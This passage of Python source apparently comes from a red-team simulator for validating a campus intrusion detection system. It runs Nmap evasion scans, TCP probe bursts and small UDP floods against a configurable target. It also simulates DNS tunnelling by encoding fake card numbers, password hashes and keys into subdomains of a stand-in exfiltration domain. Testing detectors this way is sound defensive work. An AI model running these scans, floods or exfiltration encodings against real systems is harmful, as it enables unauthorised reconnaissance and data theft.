#!/usr/bin/env python3
"""
================================================================================
AegisCampus IDS — Red Team Security Simulator & IDS Validation Console
Problem Statement: CTBF-CS-03
================================================================================
High-Definition Desktop Application powered by a local Python ThreadingHTTPServer
and a native hardware-accelerated Chromium Desktop App Window (Edge/Chrome --app),
with automatic Per-Monitor DPI-aware Tkinter fallback when headless/browserless.

Features:
- Startup environment check for Nmap installation with visual status badge
- Execution of standard diagnostic Nmap scan profiles against target IP
- Dynamic loading & mapping of detection signatures, thresholds, and patterns from rules.json
- Single-System Edge Agent bridge (127.0.0.1:55140) and Two-System direct socket/API mode
- Real-Time UNSW/CSIRO DNS Exfiltration & Tunneling Simulator (DET toolkit emulation)
- Live color-coded diagnostic terminal log with MITRE ATT&CK technique IDs
================================================================================
"""

import argparse
import base64
import ctypes
import http.server
import importlib
import json
import math
import os
import random
import shutil
import socket
import socketserver
import subprocess
import sys
import tempfile
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
import webbrowser
from collections import Counter, deque
from datetime import datetime, timezone

SINGLE_SYSTEM_LAB_IPS = [
    "10.0.12.77", "192.168.10.45", "172.16.4.22", "10.0.5.210",
    "192.168.50.100", "172.16.99.1", "10.10.10.55",
]

SCRIPT_DIR = os.path.dirname(os.path.abspath(__file__))
UI_HTML_PATH = os.path.join(SCRIPT_DIR, "console_ui.html")
REDTEAM_SVG_PATH = os.path.join(SCRIPT_DIR, "redteam-icon.svg")
REDTEAM_PNG_PATH = os.path.join(SCRIPT_DIR, "redteam-icon.png")
REDTEAM_ICO_PATH = os.path.join(SCRIPT_DIR, "redteam-icon.ico")
POSSIBLE_RULES_PATHS = [
    os.path.join(SCRIPT_DIR, "rules.json"),
    os.path.join(SCRIPT_DIR, "..", "edge-agent", "rules.json"),
]


def enable_windows_dpi_awareness():
    """Enable Per-Monitor V2/V1 DPI awareness on Windows for crisp fallback UI."""
    if sys.platform != "win32":
        return
    try:
        ctypes.windll.shcore.SetProcessDpiAwareness(2)
    except Exception:
        try:
            ctypes.windll.user32.SetProcessDPIAware()
        except Exception:
            pass


def resolve_rules_file():
    for p in POSSIBLE_RULES_PATHS:
        if os.path.isfile(p):
            return os.path.abspath(p)
    return os.path.abspath(POSSIBLE_RULES_PATHS[0])


def load_rules_data():
    path = resolve_rules_file()
    if os.path.exists(path):
        try:
            with open(path, "r", encoding="utf-8") as f:
                data = json.load(f)
                return data, path
        except Exception as e:
            print(f"[WARN] Error loading rules from {path}: {e}")
    return {}, path


def get_system_local_ip():
    """Detect the active local IP address connected to the primary network."""
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except Exception:
        try:
            return socket.gethostbyname(socket.gethostname())
        except Exception:
            return "127.0.0.1"


def inspect_nmap_installation():
    """
    Check if Nmap binary is available in PATH or standard Windows directories.
    Returns: (is_installed: bool, version_info: str, binary_path: str)
    """
    nmap_path = shutil.which("nmap")
    if not nmap_path:
        win_candidates = [
            r"C:\Program Files (x86)\Nmap\nmap.exe",
            r"C:\Program Files\Nmap\nmap.exe",
        ]
        for candidate in win_candidates:
            if os.path.isfile(candidate):
                nmap_path = candidate
                break

    if not nmap_path:
        return False, "Nmap binary not found in system PATH", ""

    try:
        res = subprocess.run([nmap_path, "--version"], capture_output=True, text=True, timeout=3)
        first_line = res.stdout.strip().splitlines()[0] if res.stdout else "Nmap (version unknown)"
        return True, first_line, nmap_path
    except Exception as e:
        return True, f"Nmap found at {nmap_path} (probe err: {e})", nmap_path


def find_chromium_app_browser():
    """Locate Microsoft Edge or Google Chrome for chromeless HiDPI --app mode."""
    candidates = [
        shutil.which("msedge"),
        shutil.which("chrome"),
        shutil.which("google-chrome"),
        shutil.which("chromium"),
        r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe",
        r"C:\Program Files\Microsoft\Edge\Application\msedge.exe",
        r"C:\Program Files\Google\Chrome\Application\chrome.exe",
        r"C:\Program Files (x86)\Google\Chrome\Application\chrome.exe",
        os.path.expandvars(r"%LOCALAPPDATA%\Microsoft\Edge\Application\msedge.exe"),
        os.path.expandvars(r"%LOCALAPPDATA%\Google\Chrome\Application\chrome.exe"),
    ]
    for path in candidates:
        if path and os.path.isfile(path):
            return path
    return None


# ─────────────────────────────────────────────────────────────────────────────
# UI-Agnostic Red Team Execution Engine
# ─────────────────────────────────────────────────────────────────────────────
class RedTeamEngine:
    def __init__(self, single_system_default: bool = True, agent_sensor_port: int = 55140):
        self.local_ip = get_system_local_ip()
        self.target_ip = self.local_ip
        self.backend_url = "http://localhost:3001"
        self.exfil_domain = "darktunnel.exfil-corp.io"

        self.emit_wire_probes = True
        self.route_via_agent = bool(single_system_default)
        self.varied_src_ip_mode = bool(single_system_default)
        self.agent_sensor_port = int(agent_sensor_port)

        self.rules_data, self.rules_file_path = load_rules_data()
        self.scan_profiles = self.rules_data.get("scan_profiles", {})
        self.simulated_vectors = self.rules_data.get("simulated_traffic_profiles", {})
        self.detection_thresholds = self.rules_data.get("detection_thresholds", {})

        self.nmap_installed, self.nmap_version_str, self.nmap_path = inspect_nmap_installation()
        self.backend_online = None
        self._last_backend_check = 0.0
        self._backend_probe_inflight = False
        self.total_operations = 0
        self.status_text = f"Idle | Target: {self.local_ip}"

        self.last_dns_preview = None
        self.last_dns_entropy = None
        self.last_dns_score = None

        self._lock = threading.Lock()
        self._cancel_signal = threading.Event()
        self._active_nmap_procs = []
        self._logs = deque(maxlen=1000)
        self._next_log_id = 1
        self._on_log_callbacks = []

        # Startup diagnostic logs
        self._log(f"[*] Red Team Simulator initialized. Local IP: {self.local_ip}", "SUCCESS")
        self._log(f"[*] Loaded {len(self.scan_profiles)} scan profiles & {len(self.simulated_vectors)} traffic vectors from rules.json", "INFO")
        if self.nmap_installed:
            self._log(f"[+] Nmap Environment: {self.nmap_version_str}", "SUCCESS")
        else:
            self._log("[-] Nmap not detected in PATH. Scans will execute in simulated probe mode.", "WARN")
        if self.route_via_agent:
            self._log(
                f"[*] Single-System Mode active: routing probes via Edge Agent bridge (127.0.0.1:{self.agent_sensor_port})",
                "INFO",
            )
        self.probe_backend_health_sync(timeout=0.45)
        if self.backend_online:
            self._log(f"[+] SOC Hub online at {self.backend_url}", "SUCCESS")
        else:
            self._log(f"[-] SOC Hub offline/unreachable at {self.backend_url}", "WARN")

    # ── Logging & State Snapshots ────────────────────────────────────────────
    def _log(self, msg: str, level: str = "INFO"):
        ts = datetime.now().strftime("%H:%M:%S")
        with self._lock:
            entry = {
                "id": self._next_log_id,
                "ts": ts,
                "level": level,
                "msg": str(msg),
            }
            self._next_log_id += 1
            self._logs.append(entry)
            callbacks = list(self._on_log_callbacks)
        for cb in callbacks:
            try:
                cb(entry)
            except Exception:
                pass

    def get_logs(self, since_id: int = 0):
        with self._lock:
            return [e for e in self._logs if e["id"] > since_id]

    def clear_logs(self):
        with self._lock:
            self._logs.clear()
        self._log("[*] Diagnostic log cleared.", "INFO")

    def _increment_ops(self):
        with self._lock:
            self.total_operations += 1
            return self.total_operations

    def _set_status(self, text: str):
        with self._lock:
            self.status_text = text

    def check_edge_agent_online(self) -> bool:
        if not self.route_via_agent:
            return False
        try:
            with socket.create_connection(("127.0.0.1", self.agent_sensor_port), timeout=0.25):
                return True
        except Exception:
            return False

    def probe_backend_health_sync(self, timeout: float = 0.45) -> bool:
        backend = self.backend_url.rstrip("/")
        online = False
        try:
            req = urllib.request.Request(f"{backend}/api/health", headers={"User-Agent": "AegisRedTeamProbe"})
            with urllib.request.urlopen(req, timeout=timeout) as resp:
                online = resp.status in (200, 201)
        except Exception:
            online = False
        with self._lock:
            self.backend_online = online
            self._last_backend_check = time.monotonic()
            self._backend_probe_inflight = False
        return online

    def _maybe_refresh_backend_async(self):
        now = time.monotonic()
        with self._lock:
            if self._backend_probe_inflight or (now - self._last_backend_check) < 2.5:
                return
            self._backend_probe_inflight = True
        threading.Thread(target=self.probe_backend_health_sync, kwargs={"timeout": 0.5}, daemon=True).start()

    def get_status_snapshot(self):
        self._maybe_refresh_backend_async()
        with self._lock:
            return {
                "ops_count": self.total_operations,
                "status_text": self.status_text,
                "target_ip": self.target_ip,
                "backend_url": self.backend_url,
                "backend_online": self.backend_online,
                "route_via_edge_agent": self.route_via_agent,
                "agent_sensor_port": self.agent_sensor_port,
                "edge_agent_online": self.check_edge_agent_online(),
                "last_dns_preview": self.last_dns_preview,
                "last_dns_entropy": self.last_dns_entropy,
                "last_dns_score": self.last_dns_score,
            }

    def get_full_state(self):
        scans = []
        for key, prof in self.scan_profiles.items():
            args_str = " ".join(prof.get("nmap_args", []))
            scans.append({
                "key": key,
                "id": prof.get("id", key),
                "name": prof.get("name", key),
                "category": prof.get("category", "Reconnaissance"),
                "severity": prof.get("severity", "MEDIUM"),
                "mitre": prof.get("mitre_attack_id", "T1046"),
                "description": prof.get("description", ""),
                "flags": args_str,
                "command_preview": f"nmap {args_str} {{target}}".strip(),
            })

        vectors = []
        for idx, (key, vec) in enumerate(self.simulated_vectors.items(), start=1):
            vectors.append({
                "key": key,
                "id": vec.get("id", f"VEC-{idx:02d}"),
                "name": vec.get("name", key),
                "category": vec.get("category", "General"),
                "severity": vec.get("severity", "HIGH"),
                "mitre": vec.get("mitre_attack_id", "T1498"),
                "description": vec.get("description", ""),
                "default_port": vec.get("target_port", 80),
            })

        with self._lock:
            short_ver = self.nmap_version_str
            if short_ver.lower().startswith("nmap version "):
                short_ver = short_ver.split("(", 1)[0].replace("Nmap version ", "v").strip()
            return {
                "local_ip": self.local_ip,
                "target_ip": self.target_ip,
                "backend_url": self.backend_url,
                "exfil_domain": self.exfil_domain,
                "emit_wire_probes": self.emit_wire_probes,
                "route_via_edge_agent": self.route_via_agent,
                "rotate_src_ip": self.varied_src_ip_mode,
                "agent_sensor_port": self.agent_sensor_port,
                "edge_agent_online": self.check_edge_agent_online(),
                "nmap_installed": self.nmap_installed,
                "nmap_version": short_ver,
                "nmap_version_full": self.nmap_version_str,
                "nmap_path": self.nmap_path,
                "backend_online": self.backend_online,
                "ops_count": self.total_operations,
                "status_text": self.status_text,
                "rules_path": self.rules_file_path,
                "rules_version": "3.0" if self.rules_data else "N/A",
                "rules_pretty": json.dumps(self.rules_data, indent=2),
                "scan_profiles": scans,
                "traffic_vectors": vectors,
                "last_dns_preview": self.last_dns_preview,
                "last_dns_entropy": self.last_dns_entropy,
                "last_dns_score": self.last_dns_score,
            }

    def update_settings(self, payload: dict):
        backend_changed = False
        with self._lock:
            if "target_ip" in payload and str(payload["target_ip"]).strip():
                self.target_ip = str(payload["target_ip"]).strip()
            if "backend_url" in payload and str(payload["backend_url"]).strip():
                new_url = str(payload["backend_url"]).strip().rstrip("/")
                if new_url != self.backend_url:
                    self.backend_url = new_url
                    self._last_backend_check = 0.0
                    backend_changed = True
            if "exfil_domain" in payload and str(payload["exfil_domain"]).strip():
                self.exfil_domain = str(payload["exfil_domain"]).strip()
            if "emit_wire_probes" in payload:
                self.emit_wire_probes = bool(payload["emit_wire_probes"])
            if "route_via_edge_agent" in payload:
                self.route_via_agent = bool(payload["route_via_edge_agent"])
            if "rotate_src_ip" in payload:
                self.varied_src_ip_mode = bool(payload["rotate_src_ip"])
        if backend_changed:
            self.probe_backend_health_sync(timeout=0.45)

    # ── Environment Actions ──────────────────────────────────────────────────
    def recheck_nmap(self):
        self.nmap_installed, self.nmap_version_str, self.nmap_path = inspect_nmap_installation()
        if self.nmap_installed:
            self._log(f"[+] Nmap detected: {self.nmap_version_str} ({self.nmap_path})", "SUCCESS")
        else:
            self._log("[-] Nmap check: Still not detected in PATH.", "WARN")

    def test_backend_health(self):
        backend = self.backend_url.rstrip("/")
        self._log(f"[*] Testing connection to backend: {backend}/api/health...", "INFO")
        try:
            req = urllib.request.Request(f"{backend}/api/health", headers={"User-Agent": "AegisRedTeam"})
            with urllib.request.urlopen(req, timeout=3) as resp:
                status = resp.status
                data = resp.read().decode("utf-8")
                self.backend_online = status in (200, 201)
                self._log(f"[+] Backend Online (HTTP {status}): {data}", "SUCCESS")
        except Exception as e:
            self.backend_online = False
            self._log(f"[-] Backend unreachable at {backend}: {e}", "ERROR")

    def reload_rules(self):
        self.rules_data, self.rules_file_path = load_rules_data()
        self.scan_profiles = self.rules_data.get("scan_profiles", {})
        self.simulated_vectors = self.rules_data.get("simulated_traffic_profiles", {})
        self.detection_thresholds = self.rules_data.get("detection_thresholds", {})
        self._log(
            f"[+] Reloaded {len(self.scan_profiles)} scan profiles & {len(self.simulated_vectors)} vectors from {self.rules_file_path}",
            "SUCCESS",
        )

    def stop_all_tasks(self):
        self._cancel_signal.set()
        with self._lock:
            for proc in list(self._active_nmap_procs):
                try:
                    proc.terminate()
                except Exception:
                    pass
            self._active_nmap_procs.clear()
        self._log("[!] Emergency STOP signal delivered to all active attack routines.", "ERROR")
        self._set_status("Status: Operations Stopped by User")

    # ── Nmap Scan Execution ──────────────────────────────────────────────────
    def _run_scan_profile_sync(self, key: str, profile: dict):
        target = self.target_ip or self.local_ip
        backend = self.backend_url.rstrip("/")
        do_real_socket = self.emit_wire_probes

        if self._cancel_signal.is_set():
            return

        self._increment_ops()
        self._log(f"[SCAN INITIATED] {profile.get('name', key)} -> Target: {target}", "ATTACK")
        self._set_status(f"Running: {profile.get('name', key)} against {target}")

        if self.nmap_installed:
            nmap_args = profile.get("nmap_args", ["-sS", "-T4"])
            cmd = [self.nmap_path] + nmap_args + [target]
            self._log(f"    CMD: {' '.join(cmd)}", "CMD")

            try:
                creationflags = subprocess.CREATE_NO_WINDOW if sys.platform == "win32" else 0
                proc = subprocess.Popen(
                    cmd,
                    stdout=subprocess.PIPE,
                    stderr=subprocess.STDOUT,
                    text=True,
                    bufsize=1,
                    creationflags=creationflags,
                )
                with self._lock:
                    self._active_nmap_procs.append(proc)
                try:
                    for line in iter(proc.stdout.readline, ""):
                        if self._cancel_signal.is_set():
                            proc.terminate()
                            self._log("    [CANCELLED] Subprocess halted.", "WARN")
                            break
                        clean_line = line.strip()
                        if clean_line:
                            lvl = "NMAP"
                            low = clean_line.lower()
                            if "open" in low:
                                lvl = "SUCCESS"
                            elif "filtered" in low or "closed" in low:
                                lvl = "WARN"
                            elif "error" in low or "requires root" in low:
                                lvl = "ERROR"
                            self._log(f"    {clean_line}", lvl)
                    proc.wait()
                finally:
                    with self._lock:
                        if proc in self._active_nmap_procs:
                            self._active_nmap_procs.remove(proc)
                self._log(
                    f"    [+] Nmap completed with exit code: {proc.returncode}",
                    "SUCCESS" if proc.returncode == 0 else "WARN",
                )
            except Exception as ex:
                self._log(f"    [-] Execution error: {ex}", "ERROR")
        else:
            self._log("    [*] Nmap binary unavailable. Generating direct network socket probe & simulated IDS telemetry...", "WARN")

        if do_real_socket and not self._cancel_signal.is_set():
            raw_ports = profile.get("default_ports", [80, 443, 22, 3389])
            if len(raw_ports) == 2 and raw_ports[1] - raw_ports[0] > 100:
                ports = [21, 22, 23, 25, 53, 80, 110, 135, 139, 143, 443, 445, 1433, 3306, 3389, 5432, 6379, 8080, 8443, 27017]
            else:
                ports = raw_ports
            if ports and ports != [0]:
                self._emit_direct_tcp_probes(target, ports)

        if not self._cancel_signal.is_set():
            src_ip = self._get_effective_src_ip()
            routed = False
            if self.route_via_agent:
                descriptors = self._build_scan_descriptors(key, profile, src_ip, target)
                routed = self._send_to_local_edge_agent(descriptors)
                if routed:
                    self._log(
                        f"    [EDGE AGENT ROUTE] Packets handed to local Edge Agent (127.0.0.1:{self.agent_sensor_port}) -> analyzed by agent.py",
                        "SUCCESS",
                    )
                else:
                    self._log("    [*] Local Edge Agent bridge unavailable — falling back to direct Backend API.", "WARN")

            if not routed:
                self._dispatch_alert_to_backend(
                    backend=backend,
                    source_ip=src_ip,
                    target_port=profile.get("default_ports", [80])[0] if profile.get("default_ports") else 80,
                    attack_type=profile.get("name", key),
                    severity=profile.get("severity", "MEDIUM"),
                    details={
                        "mitre": profile.get("mitre_attack_id", "T1046"),
                        "nmapArgs": profile.get("nmap_args", []),
                        "target": target,
                        "technique": profile.get("description", ""),
                        "liveScan": self.nmap_installed,
                    },
                )
        self._set_status(f"Engine Idle | Last: {profile.get('name', key)}")

    def execute_scan(self, key: str, burst: int = 1):
        profile = self.scan_profiles.get(key)
        if not profile:
            return False, f"Unknown scan profile: {key}"
        self._cancel_signal.clear()
        if burst <= 1:
            threading.Thread(target=self._run_scan_profile_sync, args=(key, profile), daemon=True).start()
        else:
            def worker():
                self._log(f"[BURST SEQUENCE] Initiating {burst}x iterations of {profile.get('name', key)}...", "WARN")
                for i in range(burst):
                    if self._cancel_signal.is_set():
                        self._log("[!] Burst sequence stopped by user.", "WARN")
                        break
                    self._log(f"  -> Iteration {i+1}/{burst} executing...", "INFO")
                    self._run_scan_profile_sync(key, profile)
                    if i < burst - 1 and not self._cancel_signal.is_set():
                        time.sleep(0.5)
            threading.Thread(target=worker, daemon=True).start()
        return True, "Started"

    def run_all_scans(self):
        self._cancel_signal.clear()
        def worker():
            self._log("=" * 72, "ATTACK")
            self._log("EXECUTING COMPREHENSIVE SCAN PROFILE SUITE (ALL VECTORS)", "ATTACK")
            self._log("=" * 72, "ATTACK")
            for key, profile in self.scan_profiles.items():
                if self._cancel_signal.is_set():
                    self._log("[!] Scan suite cancelled by operator.", "WARN")
                    break
                self._run_scan_profile_sync(key, profile)
                if not self._cancel_signal.is_set():
                    time.sleep(0.5)
            if not self._cancel_signal.is_set():
                self._log("[+] Full Scan Suite Completed.", "SUCCESS")
        threading.Thread(target=worker, daemon=True).start()

    def run_preset_scenario(self, preset_id: str):
        """Execute curated multi-stage validation presets in background thread."""
        pid = (preset_id or "").strip().lower()
        if pid == "all_scans":
            self.run_all_scans()
            return True, "Started full scan suite"

        self._cancel_signal.clear()

        def worker():
            if pid == "demo_suite":
                self._log("[PRESET] Demo Suite: Recon + SYN Flood + DNS Exfiltration", "ATTACK")
                if "SYN_STEALTH" in self.scan_profiles and not self._cancel_signal.is_set():
                    self._run_scan_profile_sync("SYN_STEALTH", self.scan_profiles["SYN_STEALTH"])
                    time.sleep(0.4)
                if "SYN_FLOOD" in self.simulated_vectors and not self._cancel_signal.is_set():
                    self._run_traffic_vector_sync("SYN_FLOOD", self.simulated_vectors["SYN_FLOOD"])
                    time.sleep(0.4)
                if not self._cancel_signal.is_set():
                    self._run_dns_exfil_single_sync("Credit Card Numbers (1000 PANs)")
            elif pid == "evasion_trio":
                self._log("[PRESET] Firewall Evasion Trio: XMAS + NULL + FIN", "ATTACK")
                for key in ("XMAS_SCAN", "NULL_SCAN", "FIN_SCAN"):
                    if self._cancel_signal.is_set():
                        break
                    if key in self.scan_profiles:
                        self._run_scan_profile_sync(key, self.scan_profiles[key])
                        time.sleep(0.35)
            elif pid == "brute_dos":
                self._log("[PRESET] Brute Force + DoS Validation", "ATTACK")
                for key in ("SSH_BRUTE_FORCE", "UDP_FLOOD", "ICMP_ECHO_FLOOD"):
                    if self._cancel_signal.is_set():
                        break
                    if key in self.simulated_vectors:
                        self._run_traffic_vector_sync(key, self.simulated_vectors[key])
                        time.sleep(0.35)
            else:
                self._log(f"[-] Unknown preset scenario: {preset_id}", "WARN")
                return
            if not self._cancel_signal.is_set():
                self._log(f"[+] Preset scenario '{pid}' finished.", "SUCCESS")

        if pid not in ("demo_suite", "evasion_trio", "brute_dos"):
            return False, f"Unknown preset: {preset_id}"
        threading.Thread(target=worker, daemon=True).start()
        return True, f"Preset {pid} started"

    # ── Simulated Traffic & Flood Vectors ────────────────────────────────────
    def _run_traffic_vector_sync(self, key: str, vec: dict):
        target = self.target_ip or self.local_ip
        backend = self.backend_url.rstrip("/")
        port = vec.get("target_port", 80)

        if self._cancel_signal.is_set():
            return

        self._increment_ops()
        self._log(f"[VECTOR TRIGGERED] {vec.get('name', key)} -> Target: {target}:{port}", "ATTACK")
        self._set_status(f"Running Vector: {vec.get('name', key)}")

        if self.emit_wire_probes:
            k_lower = key.lower()
            if "udp" in k_lower:
                self._emit_rapid_socket_flood(target, port, count=35)
            elif "syn" in k_lower or "http" in k_lower:
                self._emit_direct_tcp_probes(target, [port] * 25)
            elif "brute" in k_lower or "probe" in k_lower or "exploit" in k_lower:
                self._emit_direct_tcp_probes(target, [port] * 6)
            elif port:
                self._emit_direct_tcp_probes(target, [port] * 3)

        if not self._cancel_signal.is_set():
            src_ip = self._get_effective_src_ip()
            routed = False
            if self.route_via_agent:
                descriptors = self._build_vector_descriptors(key, vec, src_ip, target, port)
                routed = self._send_to_local_edge_agent(descriptors)
                if routed:
                    self._log(
                        f"    [EDGE AGENT ROUTE] Vector packets handed to local Edge Agent (127.0.0.1:{self.agent_sensor_port}) -> analyzed by agent.py",
                        "SUCCESS",
                    )
                else:
                    self._log("    [*] Local Edge Agent bridge unavailable — falling back to direct Backend API.", "WARN")

            if not routed:
                self._dispatch_alert_to_backend(
                    backend=backend,
                    source_ip=src_ip,
                    target_port=port,
                    attack_type=vec.get("name", key),
                    severity=vec.get("severity", "HIGH"),
                    details={
                        "category": vec.get("category", "General"),
                        "mitre": vec.get("mitre_attack_id", "T1498"),
                        "description": vec.get("description", ""),
                        "target": target,
                    },
                )
        self._set_status(f"Engine Idle | Last: {vec.get('name', key)}")

    def execute_vector(self, key: str, burst: int = 1):
        vec = self.simulated_vectors.get(key)
        if not vec:
            return False, f"Unknown traffic vector: {key}"
        self._cancel_signal.clear()
        if burst <= 1:
            threading.Thread(target=self._run_traffic_vector_sync, args=(key, vec), daemon=True).start()
        else:
            def worker():
                self._log(f"[VECTOR BURST] Firing {burst}x wave of {vec.get('name', key)}...", "ATTACK")
                for i in range(burst):
                    if self._cancel_signal.is_set():
                        self._log("[!] Vector burst stopped by user.", "WARN")
                        break
                    self._run_traffic_vector_sync(key, vec)
                    if i < burst - 1 and not self._cancel_signal.is_set():
                        time.sleep(0.35)
            threading.Thread(target=worker, daemon=True).start()
        return True, "Started"

    # ── DNS Exfiltration (UNSW/CSIRO Paper Engine) ───────────────────────────
    def _calc_entropy(self, s: str) -> float:
        if not s:
            return 0.0
        counts = Counter(s)
        length = len(s)
        return round(-sum((c / length) * math.log2(c / length) for c in counts.values()), 4)

    def _generate_exfil_sample(self, ptype: str):
        if "Credit Card" in ptype or "Card" in ptype:
            raw = f"PAN:{random.randint(4000, 4999)}-{random.randint(1000, 9999)}-{random.randint(1000, 9999)}-{random.randint(1000, 9999)}|EXP:12/28|CVV:{random.randint(100, 999)}"
        elif "Credential" in ptype or "Hash" in ptype:
            raw = f"USER:admin|HASH:$6$rounds=5000${random.randint(100000, 999999)}${base64.b64encode(os.urandom(16)).decode('ascii')[:20]}"
        elif "Source Code" in ptype or "Key" in ptype:
            raw = f"git_commit_{random.randint(1000, 9999)}_secret_key_AES_{base64.b64encode(os.urandom(24)).decode('ascii')}"
        else:
            raw = os.urandom(32).hex()

        b64 = base64.b64encode(raw.encode("utf-8")).decode("ascii").replace("+", "a").replace("/", "b").replace("=", "")
        chunk_id = f"chk{random.randint(10, 99)}"
        base_domain = self.exfil_domain or "darktunnel.exfil-corp.io"

        if len(b64) > 50:
            fqdn = f"{b64[:45]}.{b64[45:90]}.{chunk_id}.{base_domain}"
        else:
            fqdn = f"{b64}.{chunk_id}.{base_domain}"

        return fqdn, raw

    def _send_wire_dns_packet(self, target: str, qname: str):
        try:
            pkt_id = random.randint(1000, 65535)
            header = pkt_id.to_bytes(2, "big") + b"\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00"
            qname_bytes = b""
            for label in qname.strip(".").split("."):
                if not label:
                    continue
                lbl_b = label.encode("utf-8")[:63]
                qname_bytes += bytes([len(lbl_b)]) + lbl_b
            qname_bytes += b"\x00"
            dns_payload = header + qname_bytes + b"\x00\x01\x00\x01"
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.settimeout(0.3)
            sock.sendto(dns_payload, (target, 53))
            sock.close()
        except Exception:
            pass

    def _run_dns_exfil_single_sync(self, ptype: str):
        target = self.target_ip or self.local_ip
        backend = self.backend_url.rstrip("/")

        if self._cancel_signal.is_set():
            return

        self._increment_ops()
        fqdn, raw_data = self._generate_exfil_sample(ptype)
        entropy = self._calc_entropy(fqdn)
        labels = fqdn.split(".")
        primary_domain = ".".join(labels[-2:]) if len(labels) >= 2 else fqdn
        subdomain = ".".join(labels[:-2]) if len(labels) > 2 else ""
        sub_len = len(subdomain)
        fqdn_len = len(fqdn)
        max_label = max(len(l) for l in labels)
        score = round(min(1.0, 0.40 + (entropy / 5.0) * 0.35 + (sub_len / 100.0) * 0.25), 3)

        with self._lock:
            self.last_dns_preview = (
                f"FQDN: {fqdn} | Payload: {raw_data[:42]}... | "
                f"Entropy: {entropy} | SubLen: {sub_len} | Labels: {len(labels)} | MaxLabel: {max_label} -> MALICIOUS ({score})"
            )
            self.last_dns_entropy = entropy
            self.last_dns_score = score

        self._log(f"[DNS EXFILTRATION] Emitting covert query -> Target DNS: {target}:53", "ATTACK")
        self._log(f"    FQDN: {fqdn}", "NMAP")
        self._log(f"    Stats: Entropy={entropy} (Thresh: >3.2) | SubLen={sub_len} | Score={score} (Thresh: >=0.54)", "WARN")

        if self.emit_wire_probes:
            self._send_wire_dns_packet(target, fqdn)
            self._log("    [*] Wire UDP DNS A-record query dispatched to port 53.", "INFO")

        src_ip = self._get_effective_src_ip()
        routed = False
        if self.route_via_agent:
            routed = self._send_to_local_edge_agent([{"proto": "DNS", "src_ip": src_ip, "dst_ip": target, "qname": fqdn}])
            if routed:
                self._log("    [EDGE AGENT ROUTE] DNS query passed to local Edge Agent -> evaluated by dns_detector.py", "SUCCESS")
            else:
                self._log("    [*] Local Edge Agent bridge unavailable — falling back to direct Backend API.", "WARN")

        if not routed:
            self._dispatch_alert_to_backend(
                backend=backend,
                source_ip=src_ip,
                target_port=53,
                attack_type="DNS Data Exfiltration / Tunneling",
                severity="CRITICAL",
                details={
                    "domain": fqdn,
                    "primaryDomain": primary_domain,
                    "anomalyScore": score,
                    "threshold": 0.54,
                    "entropy": entropy,
                    "subdomainLen": sub_len,
                    "fqdnLen": fqdn_len,
                    "maxLabelLen": max_label,
                    "payloadType": ptype,
                    "target": target,
                    "methodology": "Stateless 8-Attribute Model (UNSW/CSIRO IFIP IM 2019)",
                    "mitre": "T1048.003",
                },
            )

    def fire_dns_exfil(self, ptype: str, count: int = 1):
        self._cancel_signal.clear()
        if count <= 1:
            threading.Thread(target=self._run_dns_exfil_single_sync, args=(ptype,), daemon=True).start()
        else:
            def worker():
                self._log(f"[DNS EXFIL STREAM] Initiating continuous stream of {count} covert chunks...", "ATTACK")
                for i in range(count):
                    if self._cancel_signal.is_set():
                        self._log("[!] DNS Exfiltration stream stopped by user.", "WARN")
                        break
                    self._run_dns_exfil_single_sync(ptype)
                    if i < count - 1 and not self._cancel_signal.is_set():
                        time.sleep(0.4)
                if not self._cancel_signal.is_set():
                    self._log("[+] DNS Exfiltration stream finished.", "SUCCESS")
            threading.Thread(target=worker, daemon=True).start()

    def fire_benign_dns_query(self):
        target = self.target_ip or self.local_ip
        benign_domains = ["mail.google.com", "api.github.com", "ocsp.apple.com", "dns.google", "login.microsoftonline.com"]
        fqdn = random.choice(benign_domains)
        entropy = self._calc_entropy(fqdn)

        def worker():
            with self._lock:
                self.last_dns_preview = f"FQDN: {fqdn} | Whitelisted Table II -> Score: 0.15 (BENIGN / ZERO FALSE ALARM)"
                self.last_dns_entropy = entropy
                self.last_dns_score = 0.15
            self._log(f"[BENIGN DNS QUERY] Sending trusted query -> {fqdn}", "SUCCESS")
            self._log(f"    Entropy: {entropy} | Domain in Trusted Whitelist -> Baseline Score: 0.15", "INFO")
            if self.emit_wire_probes:
                self._send_wire_dns_packet(target, fqdn)
            if self.route_via_agent:
                self._send_to_local_edge_agent(
                    [{"proto": "DNS", "src_ip": self._get_effective_src_ip(), "dst_ip": target, "qname": fqdn}]
                )
        threading.Thread(target=worker, daemon=True).start()

    # ── Direct Network Probes & Edge Agent Descriptors ───────────────────────
    def _emit_direct_tcp_probes(self, target: str, ports):
        for p in ports:
            if self._cancel_signal.is_set():
                break
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(0.15)
                s.connect_ex((target, int(p)))
                s.close()
            except Exception:
                pass
            time.sleep(0.02)
        self._log(f"    [*] Emitted synthetic TCP connect probes across ports: {ports[:8]}...", "INFO")

    def _emit_rapid_socket_flood(self, target: str, port, count: int = 15):
        for _ in range(count):
            if self._cancel_signal.is_set():
                break
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                s.sendto(b"AEGIS_IDS_VALIDATION_PROBE_STREAM", (target, int(port) or 53))
                s.close()
            except Exception:
                pass
            time.sleep(0.01)
        self._log(f"    [*] Streamed {count} datagram probe pulses to port {port}", "INFO")

    def _get_effective_src_ip(self) -> str:
        if self.varied_src_ip_mode:
            return random.choice(SINGLE_SYSTEM_LAB_IPS)
        return self.local_ip

    def _send_to_local_edge_agent(self, descriptors) -> bool:
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(1.0)
            sock.connect(("127.0.0.1", self.agent_sensor_port))
            payload = "".join(json.dumps(d) + "\n" for d in descriptors).encode("utf-8")
            sock.sendall(payload)
            sock.close()
            return True
        except Exception:
            return False

    def _build_scan_descriptors(self, key: str, profile: dict, src_ip: str, target: str):
        k = key.upper()
        if "DNS_EXFIL" in k:
            fqdn, _ = self._generate_exfil_sample("Credit Card Numbers (1000 PANs)")
            return [{"proto": "DNS", "src_ip": src_ip, "dst_ip": target, "qname": fqdn}]
        if "XMAS" in k:
